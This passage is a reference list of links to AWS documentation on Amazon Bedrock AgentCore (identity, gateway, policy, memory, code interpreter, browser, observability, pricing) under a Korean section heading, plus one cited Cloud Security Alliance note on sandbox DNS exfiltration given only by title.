- AWS, [AgentCore Identity](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/identity.html); [Get workload access token](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/get-workload-access-token.html); [OAuth 2.0 session binding](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/oauth2-authorization-url-session-binding.html); [On-behalf-of token exchange](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/on-behalf-of-token-exchange.html); [Scope credential provider access](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/scope-credential-provider-access.html); [Agent and workload identity (preview)](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-agent-workload-identity.html).
- AWS, [Gateway supported targets](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-supported-targets.html); [Built-in connectors](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-connectors.html); [Outbound auth](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-outbound-auth.html); [Gateway interceptors](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-interceptors.html); [HTTP Runtime target](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-http-runtime.html); [MCP semantic search](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-using-mcp-semantic-search.html).
- AWS, [Policy overview](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy.html); [Policy core concepts](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-core-concepts.html); [Authorization flow](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-authorization-flow.html); [Temporal policies](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-temporal.html); [Enforcement modes](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-enforcement-modes.html).
- AWS, [Web Search connector](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-connector-web-search-tool.html); [Managed KB connector](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-connector-managed-kb.html); [Managed KB ACL-aware retrieval](https://docs.aws.amazon.com/bedrock/latest/userguide/kb-managed-acl.html).

**기억 · 작업대 · 관찰·평가·최적화 · 확장 모듈 · 리전·요금**

- AWS, [Memory types](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/memory-types.html); [Memory strategies](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/memory-strategies.html); [Built-in strategies](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/built-in-strategies.html); [Record TTL](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/long-term-record-ttl.html); [Short-term event branching](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/short-term-create-event.html#short-term-event-branching); [AgentCore best practices](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/best-practices.html).
- AWS, [Code Interpreter tool](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/code-interpreter-tool.html); [Create Code Interpreter](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/code-interpreter-create.html). Cloud Security Alliance, [AI Sandbox DNS Exfiltration Research Note](https://labs.cloudsecurityalliance.org/research/csa-research-note-ai-sandbox-dns-exfiltration-bedrock-langsm).
- AWS, [Browser managing sessions](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/browser-managing-sessions.html); [Browser live view](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/browser-dcv-integration.html); [Browser enterprise policies](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/browser-enterprise-policies.html).
- AWS, [Observability overview](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/observability.html); [Observability get started](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/observability-get-started.html); [Configure observability](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/observability-configure.html); [Evaluations overview](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/evaluations.html); [Evaluations cross-region inference](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/evaluations-cross-region-inference.html).
- AWS, [Optimization how it works](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/optimization-how-it-works.html); [A/B testing](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/ab-testing.html); [Config bundle A/B testing](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/ab-testing-config-bundle.html).
- AWS, [AWS Agent Registry concepts](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/registry-concepts.html); [AgentCore Payments overview](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/payments.html).
- AWS, [Supported AWS Regions](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agentcore-regions.html); [AgentCore cross-region inference](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/cross-region-inference.html); [Bedrock global cross-region inference](https://docs.aws.amazon.com/bedrock/latest/userguide/global-cross-region-inference.html); [Amazon Bedrock AgentCore Pricing](https://aws.amazon.com/bedrock/agentcore/pricing/).
